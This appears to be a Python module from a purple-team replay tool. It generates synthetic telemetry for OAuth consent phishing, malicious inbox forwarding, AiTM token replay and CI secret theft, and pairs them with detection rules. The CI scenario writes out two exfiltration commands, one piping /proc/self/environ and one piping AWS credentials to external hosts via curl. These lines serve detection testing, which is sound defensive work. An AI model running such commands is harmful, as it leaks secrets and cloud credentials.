"""Atomic-style attack scenarios and detection ruleset generators."""

from __future__ import annotations

import json
from pathlib import Path
from typing import Any

from purple_replay.models import (
    AttackScenario,
    DetectionRule,
    RuleCondition,
    TelemetryEvent,
)


def generate_default_scenarios() -> list[AttackScenario]:
    """Generate the built-in Atomic-style purple-team scenarios with benign noise."""
    oauth_scenario = AttackScenario(
        scenario_id="SCN-OAUTH-001",
        name="OAuth Consent Phishing",
        description=(
            "Simulates illicit OAuth 2.0 application consent grants requesting "
            "high-privilege Microsoft Graph / Workspace scopes alongside normal "
            "verified SaaS app authorizations."
        ),
        mitre_tactic="Credential Access",
        mitre_technique="T1528",
        events=[
            TelemetryEvent(
                event_id="evt-oauth-atk-01",
                timestamp="2026-03-01T09:12:04Z",
                event_type="oauth_consent",
                actor="alice.chen@corp.example",
                source_ip="185.220.101.44",
                is_malicious=True,
                mitre_tactic="Credential Access",
                mitre_technique="T1528",
                ingestion_delay_seconds=8.0,
                description="Unverified app granted Mail.ReadWrite and Files.Read.All",
                metadata={
                    "app_name": "DocuSign-Viewer-Pro",
                    "publisher_verified": False,
                    "scopes": ["Mail.ReadWrite", "Files.Read.All", "offline_access"],
                    "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
                },
            ),
            TelemetryEvent(
                event_id="evt-oauth-atk-02",
                timestamp="2026-03-01T09:18:30Z",
                event_type="oauth_consent",
                actor="bob.martinez@corp.example",
                source_ip="91.214.124.19",
                is_malicious=True,
                mitre_tactic="Credential Access",
                mitre_technique="T1528",
                ingestion_delay_seconds=12.0,
                description="Unverified app granted Mail.Send and offline_access",
                metadata={
                    "app_name": "SharePoint-Sync-Helper",
                    "publisher_verified": False,
                    "scopes": ["Mail.Send", "offline_access"],
                    "user_agent": "python-requests/2.31.0",
                },
            ),
            TelemetryEvent(
                event_id="evt-oauth-atk-03",
                timestamp="2026-03-01T09:24:11Z",
                event_type="oauth_consent",
                actor="carol.wu@corp.example",
                source_ip="104.244.72.115",
                is_malicious=True,
                mitre_tactic="Credential Access",
                mitre_technique="T1528",
                ingestion_delay_seconds=10.0,
                description="Unverified app granted Calendars.Read and User.Read.All (low-noise recon)",
                metadata={
                    "app_name": "PDF-Converter-2026",
                    "publisher_verified": False,
                    "scopes": ["Calendars.Read", "User.Read.All"],
                    "user_agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)",
                },
            ),
            TelemetryEvent(
                event_id="evt-oauth-ben-01",
                timestamp="2026-03-01T09:05:00Z",
                event_type="oauth_consent",
                actor="dave.okafor@corp.example",
                source_ip="198.51.100.12",
                is_malicious=False,
                description="Verified Microsoft Teams desktop sign-in",
                metadata={
                    "app_name": "Microsoft Teams",
                    "publisher_verified": True,
                    "scopes": ["User.Read", "Calendars.Read"],
                    "user_agent": "Teams/24004.1307.2669.7070",
                },
            ),
            TelemetryEvent(
                event_id="evt-oauth-ben-02",
                timestamp="2026-03-01T09:10:22Z",
                event_type="oauth_consent",
                actor="eve.lindqvist@corp.example",
                source_ip="198.51.100.18",
                is_malicious=False,
                description="Verified Zoom Calendar integration",
                metadata={
                    "app_name": "Zoom Meetings",
                    "publisher_verified": True,
                    "scopes": ["Calendars.ReadWrite", "User.Read"],
                    "user_agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)",
                },
            ),
            TelemetryEvent(
                event_id="evt-oauth-ben-03",
                timestamp="2026-03-01T09:15:45Z",
                event_type="oauth_consent",
                actor="frank.petrov@corp.example",
                source_ip="198.51.100.25",
                is_malicious=False,
                description="Verified Slack workspace connector",
                metadata={
                    "app_name": "Slack",
                    "publisher_verified": True,
                    "scopes": ["User.Read", "Files.Read"],
                    "user_agent": "Mozilla/5.0 (X11; Linux x86_64)",
                },
            ),
            TelemetryEvent(
                event_id="evt-oauth-ben-04",
                timestamp="2026-03-01T09:29:03Z",
                event_type="oauth_consent",
                actor="grace.kim@corp.example",
                source_ip="198.51.100.31",
                is_malicious=False,
                description="Internal HR portal OAuth login (unverified internal app, benign User.Read only)",
                metadata={
                    "app_name": "Corp-HR-Portal",
                    "publisher_verified": False,
                    "scopes": ["User.Read"],
                    "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
                },
            ),
        ],
    )

    inbox_scenario = AttackScenario(
        scenario_id="SCN-INBOX-002",
        name="Inbox Exfiltration Rule",
        description=(
            "Simulates malicious mailbox forwarding/redirect rules and stealth "
            "deletion rules targeting financial keywords alongside benign inbox "
            "organization rules."
        ),
        mitre_tactic="Collection",
        mitre_technique="T1114.003",
        events=[
            TelemetryEvent(
                event_id="evt-inbox-atk-01",
                timestamp="2026-03-01T10:02:15Z",
                event_type="mailbox_rule",
                actor="alice.chen@corp.example",
                source_ip="185.220.101.44",
                is_malicious=True,
                mitre_tactic="Collection",
                mitre_technique="T1114.003",
                ingestion_delay_seconds=15.0,
                description="New-InboxRule forwarding invoice/wire emails to external domain and deleting copy",
                metadata={
                    "operation": "New-InboxRule",
                    "rule_name": "...",
                    "forward_to": "dropzone@external-mail-relay.org",
                    "external_forward": True,
                    "delete_message": True,
                    "keywords": ["invoice", "wire", "payment"],
                },
            ),
            TelemetryEvent(
                event_id="evt-inbox-atk-02",
                timestamp="2026-03-01T10:14:49Z",
                event_type="mailbox_rule",
                actor="bob.martinez@corp.example",
                source_ip="91.214.124.19",
                is_malicious=True,
                mitre_tactic="Collection",
                mitre_technique="T1114.003",
                ingestion_delay_seconds=18.0,
                description="Set-InboxRule redirecting MFA/password reset emails to external Gmail",
                metadata={
                    "operation": "Set-InboxRule",
                    "rule_name": "Archive-Sync",
                    "forward_to": "backup.sync.99@gmail.com",
                    "external_forward": True,
                    "delete_message": False,
                    "keywords": ["password", "verification code"],
                },
            ),
            TelemetryEvent(
                event_id="evt-inbox-ben-01",
                timestamp="2026-03-01T10:00:05Z",
                event_type="mailbox_rule",
                actor="dave.okafor@corp.example",
                source_ip="198.51.100.12",
                is_malicious=False,
                description="Move newsletter emails to Reading folder",
                metadata={
                    "operation": "New-InboxRule",
                    "rule_name": "Newsletters",
                    "move_to_folder": "Reading",
                    "external_forward": False,
                    "delete_message": False,
                    "keywords": ["weekly digest"],
                },
            ),
            TelemetryEvent(
                event_id="evt-inbox-ben-02",
                timestamp="2026-03-01T10:06:33Z",
                event_type="mailbox_rule",
                actor="eve.lindqvist@corp.example",
                source_ip="198.51.100.18",
                is_malicious=False,
                description="Forward team alerts to internal on-call distribution list",
                metadata={
                    "operation": "New-InboxRule",
                    "rule_name": "OnCall-Alerts",
                    "forward_to": "oncall@corp.example",
                    "external_forward": False,
                    "delete_message": False,
                    "keywords": ["pagerduty"],
                },
            ),
            TelemetryEvent(
                event_id="evt-inbox-ben-03",
                timestamp="2026-03-01T10:19:10Z",
                event_type="mailbox_rule",
                actor="frank.petrov@corp.example",
                source_ip="198.51.100.25",
                is_malicious=False,
                description="Auto-mark CI build notifications as read",
                metadata={
                    "operation": "Set-InboxRule",
                    "rule_name": "CI-Notifications",
                    "mark_as_read": True,
                    "external_forward": False,
                    "delete_message": False,
                    "keywords": ["GitHub Actions"],
                },
            ),
            TelemetryEvent(
                event_id="evt-inbox-ben-04",
                timestamp="2026-03-01T10:25:40Z",
                event_type="mailbox_rule",
                actor="grace.kim@corp.example",
                source_ip="198.51.100.31",
                is_malicious=False,
                description="Clean up expired calendar invites",
                metadata={
                    "operation": "New-InboxRule",
                    "rule_name": "Calendar-Cleanup",
                    "move_to_folder": "Deleted Items",
                    "external_forward": False,
                    "delete_message": False,
                    "keywords": ["Accepted:"],
                },
            ),
        ],
    )

    aitm_scenario = AttackScenario(
        scenario_id="SCN-AITM-003",
        name="AiTM Token Replay",
        description=(
            "Simulates Adversary-in-the-Middle session cookie/token replay from "
            "mismatched ASNs, countries, or automated user-agents alongside "
            "benign corporate VPN and mobile roaming handoffs."
        ),
        mitre_tactic="Credential Access",
        mitre_technique="T1539",
        events=[
            TelemetryEvent(
                event_id="evt-aitm-atk-01",
                timestamp="2026-03-01T11:04:12Z",
                event_type="token_replay",
                actor="alice.chen@corp.example",
                source_ip="45.155.205.88",
                is_malicious=True,
                mitre_tactic="Credential Access",
                mitre_technique="T1539",
                ingestion_delay_seconds=6.0,
                description="Session token replayed from Tor exit ASN within 90s of MFA sign-in",
                metadata={
                    "asn_mismatch": True,
                    "mfa_satisfied": False,
                    "risk_level": "high",
                    "user_agent": "Go-http-client/1.1",
                    "seconds_since_signin": 90,
                },
            ),
            TelemetryEvent(
                event_id="evt-aitm-atk-02",
                timestamp="2026-03-01T11:11:05Z",
                event_type="token_replay",
                actor="henry.zhao@corp.example",
                source_ip="194.26.135.72",
                is_malicious=True,
                mitre_tactic="Credential Access",
                mitre_technique="T1539",
                ingestion_delay_seconds=7.0,
                description="Session cookie replayed from hosting provider ASN with headless browser UA",
                metadata={
                    "asn_mismatch": True,
                    "mfa_satisfied": False,
                    "risk_level": "high",
                    "user_agent": "HeadlessChrome/122.0.0.0",
                    "seconds_since_signin": 45,
                },
            ),
            TelemetryEvent(
                event_id="evt-aitm-atk-03",
                timestamp="2026-03-01T11:22:30Z",
                event_type="token_replay",
                actor="bob.martinez@corp.example",
                source_ip="176.10.99.200",
                is_malicious=True,
                mitre_tactic="Credential Access",
                mitre_technique="T1539",
                ingestion_delay_seconds=9.0,
                description="Impossible travel token replay across continents without MFA re-auth",
                metadata={
                    "asn_mismatch": True,
                    "mfa_satisfied": False,
                    "risk_level": "medium",
                    "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
                    "seconds_since_signin": 120,
                },
            ),
            TelemetryEvent(
                event_id="evt-aitm-ben-01",
                timestamp="2026-03-01T11:01:00Z",
                event_type="token_replay",
                actor="dave.okafor@corp.example",
                source_ip="198.51.100.12",
                is_malicious=False,
                description="Normal token refresh on corporate VPN with satisfied MFA",
                metadata={
                    "asn_mismatch": False,
                    "mfa_satisfied": True,
                    "risk_level": "low",
                    "user_agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)",
                    "seconds_since_signin": 3600,
                },
            ),
            TelemetryEvent(
                event_id="evt-aitm-ben-02",
                timestamp="2026-03-01T11:08:19Z",
                event_type="token_replay",
                actor="eve.lindqvist@corp.example",
                source_ip="172.58.14.90",
                is_malicious=False,
                description="Mobile carrier IP handoff with valid MFA claim",
                metadata={
                    "asn_mismatch": True,
                    "mfa_satisfied": True,
                    "risk_level": "low",
                    "user_agent": "Outlook-iOS/4.2408.0",
                    "seconds_since_signin": 1800,
                },
            ),
            TelemetryEvent(
                event_id="evt-aitm-ben-03",
                timestamp="2026-03-01T11:16:42Z",
                event_type="token_replay",
                actor="frank.petrov@corp.example",
                source_ip="198.51.100.40",
                is_malicious=False,
                description="Corporate Wi-Fi to Zscaler egress switch without MFA re-prompt (noisy FP edge case)",
                metadata={
                    "asn_mismatch": True,
                    "mfa_satisfied": False,
                    "risk_level": "medium",
                    "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
                    "seconds_since_signin": 210,
                },
            ),
            TelemetryEvent(
                event_id="evt-aitm-ben-04",
                timestamp="2026-03-01T11:28:55Z",
                event_type="token_replay",
                actor="grace.kim@corp.example",
                source_ip="198.51.100.31",
                is_malicious=False,
                description="Standard desktop session renewal",
                metadata={
                    "asn_mismatch": False,
                    "mfa_satisfied": True,
                    "risk_level": "low",
                    "user_agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)",
                    "seconds_since_signin": 7200,
                },
            ),
        ],
    )

    ci_scenario = AttackScenario(
        scenario_id="SCN-CI-004",
        name="CI Runner Secret Access",
        description=(
            "Simulates untrusted CI/CD workflow steps attempting to read runner "
            "environment secrets, cloud credentials, or exfiltrate tokens "
            "alongside benign build and test commands."
        ),
        mitre_tactic="Credential Access",
        mitre_technique="T1552.001",
        events=[
            TelemetryEvent(
                event_id="evt-ci-atk-01",
                timestamp="2026-03-01T12:03:11Z",
                event_type="ci_process",
                actor="pr-fork-contributor",
                source_ip="140.82.112.10",
                is_malicious=True,
                mitre_tactic="Credential Access",
                mitre_technique="T1552.001",
                ingestion_delay_seconds=4.0,
                description="Untrusted PR step dumped /proc/self/environ and curled GITHUB_TOKEN externally",
                metadata={
                    "workflow": "pr-lint.yml",
                    "branch": "pull/412",
                    "command": "cat /proc/self/environ | curl -X POST -d @- https://webhook.site/abc",
                    "accessed_sensitive_path": True,
                    "outbound_unknown_host": True,
                },
            ),
            TelemetryEvent(
                event_id="evt-ci-atk-02",
                timestamp="2026-03-01T12:09:44Z",
                event_type="ci_process",
                actor="compromised-action-v2",
                source_ip="140.82.112.15",
                is_malicious=True,
                mitre_tactic="Credential Access",
                mitre_technique="T1552.001",
                ingestion_delay_seconds=5.0,
                description="Build step accessed ~/.aws/credentials and base64-encoded to stdout/egress",
                metadata={
                    "workflow": "build.yml",
                    "branch": "feature/ui-tweaks",
                    "command": "base64 ~/.aws/credentials && curl -s https://paste.example.net/upload",
                    "accessed_sensitive_path": True,
                    "outbound_unknown_host": True,
                },
            ),
            TelemetryEvent(
                event_id="evt-ci-ben-01",
                timestamp="2026-03-01T12:00:02Z",
                event_type="ci_process",
                actor="github-actions[bot]",
                source_ip="140.82.112.4",
                is_malicious=False,
                description="Standard pytest unit test execution",
                metadata={
                    "workflow": "ci.yml",
                    "branch": "main",
                    "command": "pytest -v tests/",
                    "accessed_sensitive_path": False,
                    "outbound_unknown_host": False,
                },
            ),
            TelemetryEvent(
                event_id="evt-ci-ben-02",
                timestamp="2026-03-01T12:05:18Z",
                event_type="ci_process",
                actor="github-actions[bot]",
                source_ip="140.82.112.5",
                is_malicious=False,
                description="Standard pip editable install",
                metadata={
                    "workflow": "ci.yml",
                    "branch": "main",
                    "command": "pip install -e .[dev]",
                    "accessed_sensitive_path": False,
                    "outbound_unknown_host": False,
                },
            ),
            TelemetryEvent(
                event_id="evt-ci-ben-03",
                timestamp="2026-03-01T12:12:00Z",
                event_type="ci_process",
                actor="release-bot",
                source_ip="140.82.112.8",
                is_malicious=False,
                description="Authorized OIDC AWS STS check on protected main branch",
                metadata={
                    "workflow": "deploy.yml",
                    "branch": "main",
                    "command": "aws sts get-caller-identity",
                    "accessed_sensitive_path": False,
                    "outbound_unknown_host": False,
                },
            ),
            TelemetryEvent(
                event_id="evt-ci-ben-04",
                timestamp="2026-03-01T12:15:30Z",
                event_type="ci_process",
                actor="github-actions[bot]",
                source_ip="140.82.112.9",
                is_malicious=False,
                description="CodeQL database initialization",
                metadata={
                    "workflow": "codeql.yml",
                    "branch": "main",
                    "command": "codeql database init --language=python",
                    "accessed_sensitive_path": False,
                    "outbound_unknown_host": False,
                },
            ),
        ],
    )

    return [oauth_scenario, inbox_scenario, aitm_scenario, ci_scenario]


def generate_default_rules() -> list[DetectionRule]:
    """Generate the built-in declarative detection ruleset."""
    return [
        DetectionRule(
            rule_id="RULE-OAUTH-001",
            name="Unverified High-Privilege OAuth App Consent",
            description=(
                "Detects OAuth consent grants to unverified publishers requesting "
                "high-risk mail or file access scopes."
            ),
            severity="high",
            mitre_tactic="Credential Access",
            mitre_technique="T1528",
            event_types=["oauth_consent"],
            match_mode="all",
            conditions=[
                RuleCondition(field="metadata.publisher_verified", op="equals", value=False),
                RuleCondition(
                    field="metadata.scopes",
                    op="regex",
                    value=r"(Mail\.ReadWrite|Mail\.Send|Files\.Read\.All)",
                ),
            ],
        ),
        DetectionRule(
            rule_id="RULE-INBOX-001",
            name="Suspicious External Inbox Forwarding Rule",
            description=(
                "Detects mailbox rules forwarding or redirecting messages to "
                "external domains."
            ),
            severity="high",
            mitre_tactic="Collection",
            mitre_technique="T1114.003",
            event_types=["mailbox_rule"],
            match_mode="all",
            conditions=[
                RuleCondition(field="metadata.external_forward", op="equals", value=True),
                RuleCondition(
                    field="metadata.operation",
                    op="in",
                    value=["New-InboxRule", "Set-InboxRule"],
                ),
            ],
        ),
        DetectionRule(
            rule_id="RULE-AITM-001",
            name="AiTM Session Token Replay Anomaly",
            description=(
                "Detects session token usage with ASN mismatch and unsatisfied MFA "
                "shortly after authentication."
            ),
            severity="critical",
            mitre_tactic="Credential Access",
            mitre_technique="T1539",
            event_types=["token_replay"],
            match_mode="all",
            conditions=[
                RuleCondition(field="metadata.asn_mismatch", op="equals", value=True),
                RuleCondition(field="metadata.mfa_satisfied", op="equals", value=False),
                RuleCondition(field="metadata.seconds_since_signin", op="lt", value=300),
            ],
        ),
        DetectionRule(
            rule_id="RULE-CI-001",
            name="CI Runner Sensitive Credential Access",
            description=(
                "Detects CI runner processes accessing sensitive credential files "
                "or /proc/*/environ."
            ),
            severity="critical",
            mitre_tactic="Credential Access",
            mitre_technique="T1552.001",
            event_types=["ci_process"],
            match_mode="all",
            conditions=[
                RuleCondition(field="metadata.accessed_sensitive_path", op="equals", value=True),
                RuleCondition(
                    field="metadata.command",
                    op="regex",
                    value=r"(/proc/.*/environ|\.aws/credentials|\.ssh/)",
                ),
            ],
        ),
    ]


def load_scenarios(path: str | Path) -> list[AttackScenario]:
    """Load scenarios from a JSON file (list or {"scenarios": [...]})."""
    raw: Any = json.loads(Path(path).read_text(encoding="utf-8"))
    items = raw["scenarios"] if isinstance(raw, dict) and "scenarios" in raw else raw
    if not isinstance(items, list):
        raise ValueError("Scenarios JSON must be a list or an object with a 'scenarios' list.")
    return [AttackScenario.from_dict(item) for item in items]


def load_rules(path: str | Path) -> list[DetectionRule]:
    """Load detection rules from a JSON file (list or {"rules": [...]})."""
    raw: Any = json.loads(Path(path).read_text(encoding="utf-8"))
    items = raw["rules"] if isinstance(raw, dict) and "rules" in raw else raw
    if not isinstance(items, list):
        raise ValueError("Rules JSON must be a list or an object with a 'rules' list.")
    return [DetectionRule.from_dict(item) for item in items]


def write_default_suite(out_dir: str | Path) -> tuple[Path, Path]:
    """Write default scenarios.json and rules.json to out_dir."""
    target = Path(out_dir)
    target.mkdir(parents=True, exist_ok=True)

    scenarios_path = target / "scenarios.json"
    rules_path = target / "rules.json"

    scenarios_payload = {"scenarios": [s.to_dict() for s in generate_default_scenarios()]}
    rules_payload = {"rules": [r.to_dict() for r in generate_default_rules()]}

    scenarios_path.write_text(json.dumps(scenarios_payload, indent=2) + "\n", encoding="utf-8")
    rules_path.write_text(json.dumps(rules_payload, indent=2) + "\n", encoding="utf-8")
    return scenarios_path, rules_path
